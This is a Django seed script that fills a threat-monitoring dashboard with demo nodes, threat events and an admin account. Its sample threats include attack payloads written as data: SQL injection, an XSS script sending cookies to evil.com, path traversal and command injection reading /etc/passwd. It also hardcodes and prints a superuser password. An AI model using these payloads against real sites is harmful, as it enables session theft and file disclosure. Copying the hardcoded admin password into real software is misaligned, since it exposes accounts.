"""
python manage.py seed_demo_data
Seeds the database with realistic demo nodes, threats, and traffic for development.
"""
import random
import secrets
from datetime import datetime, timedelta
from django.core.management.base import BaseCommand
from django.utils import timezone
from apps.accounts.models import User
from apps.nodes.models import Node
from apps.threats.models import ThreatEvent


THREAT_SAMPLES = [
    {
        'threat_type': 'sql_injection',
        'severity': 'high',
        'confidence_score': 0.92,
        'description': "SQL injection attempt via GET parameter 'id'.",
        'payload': "' OR '1'='1' --",
        'target_url': 'http://example.com/products?id=1',
        'mitre_attack_technique': 'T1190',
        'recommended_action': 'Block source IP, patch SQL query with parameterized statements.',
    },
    {
        'threat_type': 'xss',
        'severity': 'medium',
        'confidence_score': 0.85,
        'description': "XSS payload detected in search parameter.",
        'payload': '<script>document.location="http://evil.com/steal?c="+document.cookie</script>',
        'target_url': 'http://example.com/search?q=',
        'mitre_attack_technique': 'T1059.007',
        'recommended_action': 'Sanitize all user inputs, implement Content Security Policy.',
    },
    {
        'threat_type': 'brute_force',
        'severity': 'high',
        'confidence_score': 0.97,
        'description': "Brute force attack: 487 login attempts in 60 seconds.",
        'payload': 'POST /api/auth/login/ repeated',
        'target_url': 'http://example.com/api/auth/login/',
        'mitre_attack_technique': 'T1110',
        'recommended_action': 'Temporarily block IP, enable rate limiting on auth endpoints.',
    },
    {
        'threat_type': 'ddos',
        'severity': 'critical',
        'confidence_score': 0.99,
        'description': "DDoS flood: 15,000 requests/minute from distributed sources.",
        'payload': 'HTTP flood GET /',
        'target_url': 'http://example.com/',
        'mitre_attack_technique': 'T1498',
        'recommended_action': 'Activate DDoS protection, engage CDN rate limiting.',
    },
    {
        'threat_type': 'path_traversal',
        'severity': 'high',
        'confidence_score': 0.88,
        'description': "Directory traversal attempt targeting /etc/passwd.",
        'payload': '../../../../etc/passwd',
        'target_url': 'http://example.com/files?path=../../../../etc/passwd',
        'mitre_attack_technique': 'T1083',
        'recommended_action': 'Validate and sanitize all file path inputs.',
    },
    {
        'threat_type': 'cmd_injection',
        'severity': 'critical',
        'confidence_score': 0.94,
        'description': "OS command injection via ping diagnostic endpoint.",
        'payload': '; cat /etc/passwd',
        'target_url': 'http://example.com/api/ping?host=localhost',
        'mitre_attack_technique': 'T1059',
        'recommended_action': 'Never pass user input to shell commands. Use subprocess with args list.',
    },
    {
        'threat_type': 'anomaly',
        'severity': 'medium',
        'confidence_score': 0.76,
        'description': "Unusual traffic pattern: 10x baseline requests from single ASN.",
        'payload': '',
        'target_url': 'http://example.com/api/',
        'mitre_attack_technique': '',
        'recommended_action': 'Monitor for continued anomalous traffic, check geo-distribution.',
    },
    {
        'threat_type': 'port_scan',
        'severity': 'low',
        'confidence_score': 0.80,
        'description': "Port scan detected: 1,200 ports probed in 30 seconds.",
        'payload': 'TCP SYN scan',
        'target_url': '',
        'mitre_attack_technique': 'T1046',
        'recommended_action': 'Block scanning IP at firewall level.',
    },
]

FAKE_IPS = [
    '45.33.32.156', '192.241.200.1', '104.21.13.77', '185.220.101.45',
    '23.129.64.101', '195.54.162.111', '91.108.4.171', '178.128.55.93',
    '13.56.10.42', '203.0.113.42', '198.51.100.7', '172.64.155.209',
]

COUNTRIES = [
    ('CN', 'China'), ('RU', 'Russia'), ('US', 'United States'),
    ('DE', 'Germany'), ('BR', 'Brazil'), ('IN', 'India'),
    ('KP', 'North Korea'), ('IR', 'Iran'), ('UA', 'Ukraine'),
]

NODE_SAMPLES = [
    {'name': 'prod-web-01', 'ip_address': '10.0.1.10', 'node_type': 'web_server',  'location': 'us-east-1'},
    {'name': 'prod-web-02', 'ip_address': '10.0.1.11', 'node_type': 'web_server',  'location': 'us-east-1'},
    {'name': 'prod-db-01',  'ip_address': '10.0.2.10', 'node_type': 'database',    'location': 'us-east-1'},
    {'name': 'prod-api-01', 'ip_address': '10.0.3.10', 'node_type': 'api_gateway', 'location': 'us-west-2'},
    {'name': 'prod-lb-01',  'ip_address': '10.0.0.5',  'node_type': 'load_balancer','location': 'us-east-1'},
]


class Command(BaseCommand):
    help = 'Seed database with demo data for development'

    def add_arguments(self, parser):
        parser.add_argument('--threats', type=int, default=120, help='Number of threat events to create')
        parser.add_argument('--clear', action='store_true', help='Clear existing demo data first')

    def handle(self, *args, **options):
        if options['clear']:
            ThreatEvent.objects.all().delete()
            Node.objects.all().delete()
            self.stdout.write('Cleared existing data.')

        # Ensure admin user
        admin, created = User.objects.get_or_create(
            email='admin@cyberarmor.io',
            defaults={
                'username': 'admin',
                'first_name': 'Admin',
                'last_name': 'User',
                'role': 'admin',
                'organization': 'CyberArmor Demo',
                'is_staff': True,
                'is_superuser': True,
            }
        )
        if created:
            admin.set_password('CyberArmor2024!')
            admin.save()
            self.stdout.write(self.style.SUCCESS(f'Created admin: admin@cyberarmor.io / CyberArmor2024!'))

        # Create nodes
        nodes = []
        for nd in NODE_SAMPLES:
            node, _ = Node.objects.get_or_create(
                name=nd['name'],
                defaults={
                    **nd,
                    'owner': admin,
                    'api_key': secrets.token_hex(32),
                    'status': random.choice(['online', 'online', 'online', 'warning']),
                    'cpu_usage': random.uniform(5, 85),
                    'memory_usage': random.uniform(20, 90),
                    'disk_usage': random.uniform(10, 70),
                    'last_seen': timezone.now() - timedelta(seconds=random.randint(0, 120)),
                }
            )
            nodes.append(node)
        self.stdout.write(f'Nodes: {len(nodes)} ready.')

        # Create threats spread over last 7 days
        count = options['threats']
        now = timezone.now()
        created_count = 0

        for i in range(count):
            sample = random.choice(THREAT_SAMPLES)
            country_code, country_name = random.choice(COUNTRIES)
            detected_at = now - timedelta(
                hours=random.uniform(0, 168),
                minutes=random.randint(0, 59),
            )
            ThreatEvent.objects.create(
                node=random.choice(nodes) if random.random() > 0.1 else None,
                detected_at=detected_at,
                source_ip=random.choice(FAKE_IPS),
                source_country=country_name,
                source_city=random.choice(['Beijing', 'Moscow', 'New York', 'Berlin', 'Tehran', '']),
                request_method=random.choice(['GET', 'POST', 'POST', 'PUT']),
                user_agent=random.choice([
                    'Mozilla/5.0 (compatible; Googlebot/2.1)',
                    'sqlmap/1.7.2 (https://sqlmap.org)',
                    'python-requests/2.31.0',
                    'curl/7.88.1',
                    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                ]),
                status=random.choices(
                    ['open', 'investigating', 'mitigated', 'closed', 'false_positive'],
                    weights=[50, 20, 15, 10, 5]
                )[0],
                **{k: v for k, v in sample.items()},
            )
            created_count += 1

        self.stdout.write(self.style.SUCCESS(
            f'\n✅ Demo data seeded successfully!\n'
            f'   Nodes:    {len(nodes)}\n'
            f'   Threats:  {created_count}\n'
            f'\nLogin: admin@cyberarmor.io / CyberArmor2024!\n'
        ))
